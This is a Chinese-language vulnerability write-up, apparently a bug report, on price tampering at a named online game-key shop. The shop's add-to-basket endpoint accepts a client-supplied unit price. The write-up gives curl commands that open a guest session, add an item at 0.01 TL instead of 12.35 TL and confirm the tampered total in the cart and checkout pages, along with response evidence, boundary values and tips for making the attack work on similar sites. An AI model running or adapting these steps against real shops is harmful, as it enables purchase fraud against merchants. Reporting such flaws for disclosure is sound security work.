# oyunfor.com 加购接口信任客户端单价 → 购物车/结算金额篡改

## 结论
`POST /basket/addBasket` 把客户端提交的 `tutar` 直接当作商品单价落库，服务端不回查商品真实价格、也不重算。
配合「免登录 + 无 CSRF token + 无 Turnstile」的同接口缺失鉴权，任意游客可把 12.35 TL 的商品以 0.01 TL 加入购物车，
且 `/sepetim` 与服务端结算摘要 `/hizlial` 均原样回显篡改后的金额。

## 前置条件
- 任意游客会话：`GET /kayitol` → `Set-Cookie: PHPSESSID=<32hex>; path=/`（购物车与 PHPSESSID 绑定）
- 无需登录账号、无需 CSRF token、无需 Turnstile
- 一个在售商品的真实 `productID` 与其真实单价（先从商品页取基线，用于证明篡改发生了）

## 复现步骤

### 0) 取游客会话
```
curl -sS -k --noproxy '*' -c cj.txt -D - https://<TARGET>/kayitol -o /dev/null
```
判据：响应头出现 `Set-Cookie: PHPSESSID=...`。

### 1) 基线（证明服务端原本认识真实价 12.35 TL）
先用真实 `tutar` 加购一次，或直接读商品页价格；记录 `productPrice`。

### 2) 篡改加购：把 tutar 改成 0.01
```
curl -sS -k --noproxy '*' -b cj.txt -c cj.txt \
  -X POST 'https://<TARGET>/basket/addBasket' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://<TARGET>/sepetim' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'productID=6043&productType=1&secenekler=[]&counts=3&tutar=0.01'
```
实测响应（HTTP/2 200）：
```json
[{"productID":"6043-1","productName":"1,000 Heads Among the Trees PC Key",
  "productPrice":"0.01","countP":3,"productType":1,"productTotalPrice":0.03, ...}]
```
同商品真实 `productPrice` 为 12.35；3 件只算 0.03 TL。

### 3) 回读购物车页
```
curl -sS -k --noproxy '*' -b cj.txt https://<TARGET>/sepetim
```
判据（页面中）：
```
<input ... data-fiyat="0.01">
<div class="float-right genelToplam ">0.03 TL</div>
```

### 4) 游客结算页直接使用篡改金额
```
curl -sS -k --noproxy '*' -b cj.txt https://<TARGET>/hizlial
```
判据（页面中）：
```
1 x 0.01 TL
Ödenecek Tutar 0.01 TL
```

## 变体 / 边界（实测）
| 请求 | 结果 |
|---|---|
| `tutar=0.01` | unit 0.01 / total 0.03 → 接受 |
| `tutar=0.009999` | unit 0.009999 / total 0.03 → 接受（亚分金额不取整） |
| `tutar=0.5` | total 1.5 → 接受 |
| `tutar=999999` | total 2999997 → 接受（无上下限校验） |
| `tutar=0` | 回退真实价 12.35（只信任正数客户端值） |
| 对照 `POST /basket/updateBasket` `adet=-1/0/1.5/abc` | 全部归一为 1 → 数量字段有校验，漏洞点确定在 addBasket 的 `tutar` 单价字段 |

## 判据总结
1. addBasket 的 JSON 响应里 `productPrice` / `productTotalPrice` 等于客户端传入值 → 服务端未重算；
2. `/sepetim` 的 `data-fiyat` 与 `genelToplam` 与篡改值一致 → 已落库，不是前端显示层伪造；
3. `/hizlial`（结算摘要）同样采信 → 影响延伸到支付前的应付金额计算。

## 失败时的常见原因
- 用了不存在的 `productID` / 变体不匹配 `secenekler`、`productType` → 返回空数组或错误，先按商品页基线对齐参数形态；
- 目标同类站在 addBasket 前置了 CSRF token / Turnstile / 登录态 → 需先拿令牌或注册账号（与本站不同的独立缺口）；
- 出口代理/边缘层改写了响应，把挑战页当成 200 JSON → 先看 `-D -` 的 content-type 与 body 首字符；
- 金额被回退到真实价 → 试的是 0 或负数，改成正数小值（0.01 / 0.009999）。

## 影响与定性
- 服务端购物车与结算摘要金额被客户端控制 → 交易完整性（Integrity）破坏，可比原价低 3 个数量级以上加购；
- 本条实测未完成真实低价支付：游客下单流程在第 0 步被服务端 Turnstile 拦截，属独立缺口，报告时需分开写「金额篡改已成立 / 实付未完成」。